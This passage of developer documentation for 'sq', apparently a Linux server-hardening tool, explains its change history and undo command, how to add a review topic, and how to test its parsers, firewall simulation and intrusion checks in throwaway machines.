- They are lines in `/etc/sq/accepted.conf` (`id  level  accepted on  until  reason`). Everybody on the server can read it, so no secrets in the reason. Lines you add yourself and comments stay as they are.

For a port of Docker that is public on purpose, the marker `# sq-firewall-exception` in the compose file works too ([§13](#keeping-a-docker-port-private-or-public-on-purpose)): it moves with the project to the next server.

---

## 20. What sq changed: `sq linux history`

Every run of `sq linux` that changes something writes an entry to `/var/lib/sq/history/<number>/`, which only root can read: who ran which command and when, the commands sq ran, and a copy of each file from before the change. The last 100 entries are kept.

```text
history what sq changed on this server
      when              who     command
  #7  2026-12-24 21:10  andy    sq linux ssh update --port 2222   can be undone (3 files, 2 commands)
  #6  2026-12-24 20:55  andy    sq linux disk clean               no undo (3 commands)
  #5  2026-12-24 20:41  andy    sq linux watch update             back with sq linux watch remove (3 files, 4 commands)
```

```bash
sq linux history            # the list
sq linux history 7          # one of them: what ran, and what undoing it would change
sq linux history undo       # take back the last change that can be undone
sq linux history undo 7 --dry-run
```

**`undo`** shows the difference of every file, and the commands that make the running system use the old ones (`systemctl restart systemd-journald`, `sysctl -w vm.swappiness=60`), then asks.
- **For ssh and the firewall** it works like the change itself: a new login has to work within 120 s, or everything stays as it is now ([lockout safety](#lockout-safety-the-auto-revert-ssh-firewall)). For ufw's rule files the difference is shown as rules (`- allow 8443/tcp (sq)`), not as ufw's own chains. sq reads the rules that would come back: when they drop the next login (the SSH port was changed since, only containers get in by them, or you are connected over IPv6 and ufw had `IPV6=no` then), it says so before the question. The login test takes such an undo back; with `--no-revert`, where nothing would, it is refused.
- **For `/etc/docker/daemon.json`** it says first which containers stop with the restart, has `dockerd` check the old file, and puts the newer one back when Docker does not start with the old one. It asks whether to start containers again that the restart left stopped.
- **Later changes** of the same files are taken back too, and are named first. When a later change also touched other files, only the shared ones go back, and sq says which ones stay (`a later change is taken back only in part: #8 sq linux ssh update --port 2222 (/etc/ssh/sshd_config.d/10-sq.conf stays as it is now)`). A file that somebody else changed after sq's last change of it is named as well.
- **A copy that is gone** (somebody cleaned the folder) stops the undo: a file is only deleted when sq noted that it did not exist before. The entry being undone is never cleaned up, even when it is older than the last 100.
- An undo is an entry of its own. It is not undone itself: the list says how to get the change back, with its command, or with the numbers of all commands the undo took back (`back with the commands of #5, #8, in this order`).
- **What can't be undone** is said: installed or upgraded packages, deleted data (`clean`), and files with a secret in them, of which no copy is made. A change the auto-revert took back shows as `taken back`, also when the timer or a restart did it.

Recording never stands in the way: when an entry can't be written (a full disk), the change goes on, and sq says that it can't be undone this way. Changes made by an older sq (before this command existed) are not in the list.

---

## 21. Adding a New Topic

1. Create `src/cli/linux/<topic>.rs` with `run(args)` (routing `show` / `review` / `update` / `clean`, options without an action to `show`, and `sys::unknown_action` for the rest), a pure `review(&State) -> Vec<Finding>`, a `render_show(&State)`, and `collect_review() -> Vec<Finding>`. `collect_review` must **never exit**: a topic that doesn't apply returns one `sys::info("… (skipped)")`.
2. Findings:
   - `ok(message)` and `info(message)` for `✓` and `·`, `unchecked(message)` for a check that could not run, `warn(key, message)` and `fail(key, message)` for `⚠` and `✗`. The [levels](#the-levels) say which one it is.
   - The **key** is the finding's name inside its topic (`password-auth`, `public-port:db:5432/tcp`): what is wrong and where, in small letters, never a count, a size or an age. Accepted findings and the watch know a finding by it, so a key must not change between two versions of sq.
   - A finding that belongs to another topic gets `.owned_by("docker")`: it has one name then, wherever it shows up.
   - `.about(content)` ties a finding to the content of a file: its checksum becomes a part of the name, so accepting it says nothing about the next version of the file. The watch tells that next version, and doesn't call the old one gone.
   - `.with_fix(cmd)` adds a command. The fixes of a topic are printed one per line, each once. Use it only for a command that is safe to run as is. `.with_details(lines)` adds lines indented under the message, for explanations and commands that need a value chosen first. A command that is a decision of its own (start this unit, switch off that service) goes into the details too.
   - Text that others control (a name from a log, a comment in a file) goes through `util::printable` first.
3. Register it in `TOPICS` in `src/cli/linux/mod.rs` (name, group, actions, description, review collector, runner).
4. Reuse the shared helpers:
   - Host and privileges: `require_linux`, `container_guest`, `find_bin` / `command_exists`, `prepare_root_reads` / `exec_root_noninteractive` / `exec_root_or_user` / `read_script` / `read_file_maybe_root` / `read_text`, `sudo` / `sudo_validate`, `read_passwd` / `read_group` / `group_members`.
   - Journal: `read_journal` (root, else the user with a `complete` flag; use `-t` / `-u` filters, since `--grep` exits 1 when nothing matches) and `parse_journal_line` for `-o short-iso`.
   - Programs, containers and jobs: `proc.rs`, `jobs.rs`.
   - Writes: `write_root_file` (atomic: temporary file plus rename), and `revert::Guard` when a change can lock you out. Append to a file sq doesn't own with a root script instead of reading and rewriting it.
   - The history: `write_root_file` and `run_shown` write themselves down. Before a change that goes another way, call `history::before_change` with its files, `after_undo` with the command that makes the old file count, and `stays` with what can't be taken back.
   - Flags and questions (always through `resolve_value`, `confirm`, `ask_yes_no` or `ask_line`: they end the root shell first): `parse_or_exit`, `resolve_value` + `PromptSpec` (with `now` / `why` / `breaks` / `advice` / `ask`, rendered by `render_question`) + `ValueKind`, `begin_questions` (the `[i/n]` numbering) and `print_answers` (the `your answers:` summary), `confirm_apply`.
   - Output: `finish_topic_review` (prints a topic's review, with `--json`, `--ids`, `--all`, `--exit-code`), `row` / `table`.

   Keep parsing and review logic pure so they can be unit-tested on macOS. A test that runs a script with tools macOS doesn't have (`timeout`, `setsid`, `find -printf`, `stat -c`, `/proc`) gets `#[cfg(target_os = "linux")]`.
5. Document it here, in `md/README.md`, `README.md`, and the PDF guide.

---

## 22. Testing

- **Unit tests (any OS;** the few that run scripts with Linux tools are left out on macOS**):**
  - **Parsers:** sshd config (first-value-wins, includes, ports, `ListenAddress`, Match blocks, trailing comments, values read before sq's drop-in, options on sshd's command line), `sshd -T`, `sshd -V`, `authorized_keys` lines (options, expiry, damaged and short keys, file rights), what an SSH server offers, `ss`, `ufw status` / `ufw show added`, `iptables -S` / `ip6tables -S` / `nft -j list ruleset`, shadow / passwd / group / sudoers (`%group`, user lists, aliases, comments, tags, `Defaults !authenticate`, rules for some commands, `google-sudoers`, OS Login), sysctl files (boot order, patterns, interface gaps), `apt-get -s` simulations with versions and origins, `apt-cache policy` sources, `apt-config dump`, `dpkg-query` states, processes that still map replaced files, distro-info CSV files, `df`, `docker system df` (incl. `-v` unique image sizes) / full `docker inspect` JSON / `iptables -S DOCKER-USER` / compose `ports:` entries (short & long syntax, flow lists, IPv6, ranges, `${VAR:-default}`, the `# sq-firewall-exception` marker), the journal `cat-config` / disk usage and the values journald skips, sshd / sudo lines of the journal and of rsyslog's files (both time formats), `who`, `timedatectl` / `chronyc tracking` / `timesync-status` / `systemctl list-unit-files`, `/proc/meminfo` / `swaps` / `vmstat` / `pressure`, OOM kill reports (kernel 6.x lines captured from real container and service OOMs, plus a server-wide one) and cgroup paths, kernel messages about failing disks and filesystems, `/proc/mdstat`, `smartctl`, `systemctl show` of a unit (incl. one that no longer exists), `systemctl show` blocks of services and timers (timestamps, time spans, restarts, triggers), cron's journal lines (captured from a real Debian 12 cron with `-L 5`) and its `-L` option, `dpkg-query -S` for cron files, NFS mounts, the exim4 configuration type, full `docker inspect` state (exit code, OOM kill, restarts, health check, AppArmor profile), `docker image ls` dates and image names, the `SecurityOptions` of `docker info`, the AppArmor profile list and kernel command line, container detection, and `ps`.
  - **Review logic:** findings, names and fixes for every topic; findings shared by two topics; accepted findings that come back; the JSON form there and back.
  - **Guards and planning:** lockout guards, the revert script and its boot unit (run in a temporary folder), the proof of a new login, who can reach a port by the loaded rules, the port plan, ufw command planning and its simulation, SSH from some places only, the per-port questions and the `--allow` / `--blocked` plan (bare ports for tcp and udp, rules for both protocols split, deny rules, ports kept open by other rules, `--comment` added or updated in place), the reason shown for a rule, and the reason after the `# sq-firewall-exception:` marker, the upgrade preview (version changes and what the upgrade does), release support dates and their merge with distro-info data, the release briefing (advice, version rows, notes per host, readiness checks, steps), the time sync plan, what an undo takes back, and what the watch tells when.
  - **Output:** drop-in rendering, `daemon.json` merging (log limits, default bind for `docker run` and compose networks), the swapfile plan and the `/etc/fstab` append script, the atomic root write script, value validation (incl. timezones), dates, and the revert backup scripts.
- **`certs`, `backup`, `intrusion`:** certificates and `openssl s_client` answers from a test authority, certbot's log, the configurations of nginx (includes, quotes, Lua blocks), Apache, HAProxy, Postfix, Dovecot and Traefik, which ports are asked and which never; processes of the databases with their containers and volumes, cron and timer jobs with the scripts they start, the name pattern behind dated backup files, dumps that broke off, are packed or stand in one file with others (the real script, on files of a scratch folder), scripts for `sh` with what only bash knows; `/proc` listings, the shell parser behind the check of cron jobs and services (each suspicious command next to normal ones that look like it), dpkg's checksum lists and diversions, `authorized_keys` lines as `ssh-keygen -lf` reads them, what accounts can put in the place of a file that sq reads (a pipe, a link to a device, names with line breaks, far too much text; these run the real scripts on a scratch folder), texts made to take long, and what a change of keys, accounts and files says. For an end-to-end check, run them in a throwaway virtual machine or container: install a web, mail or database server, then plant a certificate that was renewed but not reloaded, an empty dump, or a cron job that loads a script, and compare with a stock image, which has to stay quiet. After a change of the signs of `intrusion`, run them over every script of a whole server (`/usr`, `/etc`, some 20,000 files) and look at each hit: a sign that fits a normal script is worse than none. After a change of the shell parser, compare it with the real ones: `test_what_the_shells_run` lists short scripts with the commands that `bash` and `dash` really start in them, and a new form belongs there (run it in both first). Then put a command that is never fine behind a line of many real scripts, one at a time: it has to be found in every one. Time it with short pieces of text repeated to 8 KB and to 256 KB: an account can write such a file, and every one has to take 32 times as long, not 1,000 times.
- **Compared with the real programs.** Two parts of sq say what another program will do, and a wrong answer there is worse than none. After a change, let both of them answer random questions, thousands of them:
  - **ufw** (`simulate`, `plan_ssh`, `new_port` in `firewall.rs`): its own Python modules run on a scratch folder and touch no firewall, with `ufw.util.cmd` and `cmd_pipe` replaced. Give both the same random rules and the same commands: the two lists have to be equal, and with a new SSH port the same people have to get in.
  - **`bash` and `dash`** (`backup/saves/reader.rs`): write random scripts around a stand-in for `pg_dump` that can be told to fail, and run them in both shells. sq may give no `✓` to one that ended well without a dump. Such scripts start others, and themselves: run them in a virtual machine, or with a limit (`systemd-run --user --scope -p TasksMax=300 -p MemoryMax=3G …`).
- **On a real system:** build with `./.taskfile debug`, or `./.taskfile release-linux` (x86_64 and aarch64 musl, or pass `x86_64` / `aarch64`; result in `.releases/sq-linux-<arch>`).
  - **`show` and `review`** only read: they can run on any server.
  - **`update`, `clean`, `upgrade` and `history undo`** belong in a virtual machine that can be thrown away: the cloud images of Debian and Ubuntu boot in QEMU with a small cloud-init file. Only there can everything be tried that a container can't do: a restart (the revert at boot, a VPN that comes back, ip_forward), `ssh.socket`, ufw with real traffic, swap, AppArmor, a full or damaged disk. Try at least one Debian and one Ubuntu; Ubuntu 26.04 has sudo-rs and a new set of core tools.
  - **On an Apple Silicon Mac** without a virtual machine: compile in a `rust:1-bookworm` container and run the binary in a disposable Debian container booted with systemd (`--privileged --cgroupns=host -v /sys/fs/cgroup:/sys/fs/cgroup:rw --tmpfs /run --tmpfs /run/lock`, `CMD /lib/systemd/systemd`, plus `openssh-server` and `iproute2`). A privileged container shares the kernel of the Docker VM: global `kernel.*` / `fs.*` / `vm.*` sysctls written there change the VM itself (exclude them, and don't run a real `memory update`), `swapon` would switch swap on for the whole VM, and it has no AppArmor.
